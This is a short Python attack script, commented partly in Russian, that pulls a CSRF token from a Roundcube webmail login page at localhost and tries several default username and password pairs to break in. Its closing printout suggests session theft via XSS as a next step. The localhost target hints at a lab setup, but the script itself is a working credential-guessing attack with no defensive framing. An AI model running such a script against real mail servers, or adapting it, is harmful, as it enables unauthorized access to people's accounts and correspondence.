#!/usr/bin/env python3
import requests
import re

TARGET = "http://localhost:8080"

# Получаем токен
s = requests.Session()
r = s.get(TARGET)
token = re.search(r'name="_token" value="([^"]+)"', r.text)

if not token:
    print("[!] Failed to get token")
    exit(1)

token = token.group(1)
print(f"[*] Token: {token[:20]}...")

# Пробуем залогиниться
creds = [
    ("test@localhost", "test"),
    ("admin@localhost", "admin"),
    ("user@localhost", "password"),
    ("demo@localhost", "demo"),
]

for username, password in creds:
    print(f"\n[*] Trying: {username} / {password}")
    
    data = {
        "_token": token,
        "_task": "login",
        "_action": "login",
        "_user": username,
        "_pass": password,
    }
    
    r = s.post(f"{TARGET}/?_task=login", data=data)
    
    if "Logout" in r.text or "INBOX" in r.text or "_task=mail" in r.url:
        print(f"[!!!] SUCCESS! Logged in as {username}")
        print(f"[*] URL: {r.url}")
        print(f"[*] Response length: {len(r.text)}")
        break
    else:
        print(f"[+] Failed (expected - mailhog не настроен)")

print("\n[*] Conclusion:")
print("Mailhog принимает ЛЮБЫЕ креды, но нужно:")
print("1. Правильно настроить IMAP (возможно нужен реальный mail server)")
print("2. Или создать пользователя в Roundcube БД")
print("3. Или использовать XSS для кражи сессии реального пользователя")

